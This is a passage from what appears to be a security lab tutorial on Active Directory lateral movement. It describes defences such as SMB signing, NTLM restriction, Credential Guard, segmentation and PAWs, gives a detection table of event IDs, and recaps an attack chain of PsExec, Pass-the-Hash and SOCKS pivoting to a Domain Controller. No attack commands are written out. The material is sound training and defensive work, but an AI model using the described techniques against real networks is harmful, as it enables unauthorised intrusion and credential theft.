Consider what happened in our lab: `jdoe` was a local administrator on WRK, which gave us SYSTEM access via PsExec. If that permission hadn't been there, the entire attack chain would have stalled at Task 3.

## SMB Signing

Several of the techniques we used, PsExec, SMBExec, and Pass-the-Hash over SMB, rely on SMB communication between hosts. SMB signing cryptographically verifies the integrity and origin of SMB packets, which prevents relay attacks and makes some SMB-based execution methods less reliable.

SMB signing is configured through two Group Policy settings under Computer Configuration → Security Options:

- **Microsoft network server: Digitally sign communications (always):** enforces signing on the server side.
- **Microsoft network client: Digitally sign communications (always):** enforces signing on the client side.

Both should be set to Enabled. It's worth noting that Windows Server 2025 and the latest Windows 11 builds now **require** SMB signing by default, a significant shift from previous versions where it had to be enabled manually via GPO. In our lab, we deliberately disabled SMB signing to allow the exercises to work. In a production environment, it should always be enforced.

## Restricting NTLM Authentication

Pass-the-Hash fundamentally relies on NTLM authentication. If NTLM is restricted or disabled in the domain, PtH attacks become significantly harder. Group Policy provides granular control over NTLM usage through the settings under Computer Configuration → Security Options → Network Security:

- **Restrict NTLM: NTLM authentication in this domain:** can be set to Deny All, forcing Kerberos-only authentication.
- **Restrict NTLM: Audit NTLM authentication in this domain:** enables auditing before enforcement so you can identify which services still depend on NTLM.

In practice, fully disabling NTLM is challenging because many legacy applications and services still depend on it. The recommended approach is to audit first, remediate dependencies, and then enforce restrictions incrementally. However, even partial NTLM restriction significantly reduces the PtH attack surface.

For hosts that handle sensitive credentials, **Credential Guard** provides an additional layer of protection. Credential Guard uses virtualisation-based security (VBS) to isolate LSASS secrets in a protected container, preventing tools like Mimikatz from extracting NTLM hashes and Kerberos tickets from memory, even with SYSTEM access. If Credential Guard had been enabled on WRK in our lab, the hash in `loot.txt` would never have been extractable in the first place.

## Host Firewall Rules

In a well-segmented environment, workstations should never need to communicate directly with other workstations over administrative protocols. Think about it: when does a user's laptop legitimately need to connect to another user's laptop over SMB (port 445), WinRM (port 5985), or RDP (port 3389)? Almost never.

Windows Defender Firewall rules, deployed via Group Policy, can block inbound connections on these ports between workstations while still allowing connections from legitimate management servers and jump hosts. This single control would have prevented our PsExec lateral movement to WRK in Task 3 entirely, we wouldn't have been able to reach it on port 445 from the WebServer.

## Network Segmentation

Our pivoting exercise in Task 5 worked because the WebServer had a network path to every host in the environment, including the Domain Controller. Proper network segmentation limits which hosts can talk to which, reducing the blast radius of a compromise:

- Workstations, servers, and Domain Controllers should sit on separate VLANs with firewall rules controlling traffic between them.
- East-west traffic between workstations should be blocked or heavily restricted as there's rarely a legitimate reason for workstation-to-workstation SMB or RPC.
- Domain Controllers should be on a dedicated, hardened subnet. Inbound access to DCs should be restricted to a small set of management jump hosts.
- Outbound internet access from Domain Controllers should be blocked entirely.

Segmentation doesn't prevent lateral movement altogether, but it significantly slows it down and funnels attackers through choke points where monitoring is easier.

## Privileged Access Workstations (PAWs)

A Privileged Access Workstation is a hardened, dedicated machine that an administrator uses exclusively for Tier 0 administration tasks, managing Active Directory, Group Policy, the Domain Controllers, and other critical infrastructure. Their daily-driver workstation is a completely separate machine that never sees a Tier 0 credential.

This breaks the credential theft chain at its root. Even if an attacker fully compromises an administrator's daily workstation, no Tier 0 secret ever lived in its LSASS memory. There are no Domain Admin hashes to harvest, no Kerberos TGTs to steal, no tokens to impersonate. The credentials simply aren't there. In our lab, the Domain Admin hash sitting on SERVER1 is a textbook example of why PAWs matter; a DA credential had no business being cached on a standard server.

## Monitoring and Detection

Finally, even with preventive controls in place, monitoring is essential for catching lateral movement that slips through. The Windows Event IDs we covered in Task 3 are the foundation of lateral movement detection:

|Event ID|Log|What to Alert On|
|---|---|---|
|**4624 (Type 3)**|Security|Network logon from an unexpected source, e.g., a workstation authenticating to another workstation|
|**4624 (Type 10)**|Security|Remote interactive logon (RDP) alert if a Domain Admin RDPs to a workstation|
|**4648**|Security|Explicit credential use indicates `runas`, PsExec with alternate creds, or mapped drives with different credentials|
|**7045**|System|New service installed: the hallmark of PsExec. Legitimate services rarely have short, randomised names|
|**4698**|Security|Scheduled task created: the signature of AtExec|
|**4688**|Security|Process creation with command-line logging requires the "Audit Process Creation" subcategory and command-line auditing GPO to be enabled|

For deeper visibility, [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) (a free Microsoft tool) provides process-level telemetry that the default Windows audit policy doesn't capture. Sysmon Event ID 1 (process creation with hashes and parent process details) and Event ID 10 (process access, alerts on any non-AV process opening a handle to `lsass.exe`) are particularly valuable for detecting credential theft and lateral movement tooling.

The key principle is that lateral movement generates **anomalous authentication patterns**. A single user account authenticating to dozens of hosts in quick succession, a workstation initiating SMB connections to other workstations, a service account logging on interactively; these are all signals that stand out when you have the right logging and alerting in place.


## Conclusion

Let's recap what we covered:

- **Remote execution:** We used PsExec to get a SYSTEM shell on WRK by authenticating over SMB, uploading a service binary, and executing it through the Service Control Manager. We then used Evil-WinRM to get a PowerShell session on SERVER1 through WinRM, a quieter, HTTP-based protocol that doesn't write to disk or create services. Along the way, we discovered a harvested NTLM hash sitting in the local Administrator's Documents folder on WRK.
- **Pass-the-Hash:** We took that harvested NT hash and used it to authenticate to SERVER1 as the local Administrator, without ever knowing the plaintext password. NetExec showed us that the same hash worked on both WRK and SERVER1 (the classic LAPS problem), and Impacket's `-hashes` flag got us a SYSTEM shell. On SERVER1, we discovered a Domain Admin hash that opened the door to the final objective.
- **Pivoting:** We set up an SSH SOCKS proxy through the WebServer, routing our traffic through the tunnel to reach the Domain Controller on a restricted network segment. We demonstrated this with web traffic first, watching an internal Gitea page load through the tunnel, before using the same proxy to PsExec onto the DC with the Domain Admin hash.
- **Mitigations:** We explored the defensive controls that break each of these techniques: Windows LAPS for unique local admin passwords, SMB signing and NTLM restrictions to harden authentication, host firewall rules and network segmentation to limit connectivity, and Privileged Access Workstations to keep high-value credentials off low-value hosts.

The key takeaway from this room is that lateral movement is an **iterative process**. On each new host we compromised, we found credentials that unlocked the next hop. A single NTLM hash led us from one workstation to the Domain Controller in a handful of steps. On a real engagement, this loop of move → harvest → move continues until you reach your objective and understanding how to break that loop is just as important as knowing how to exploit it.
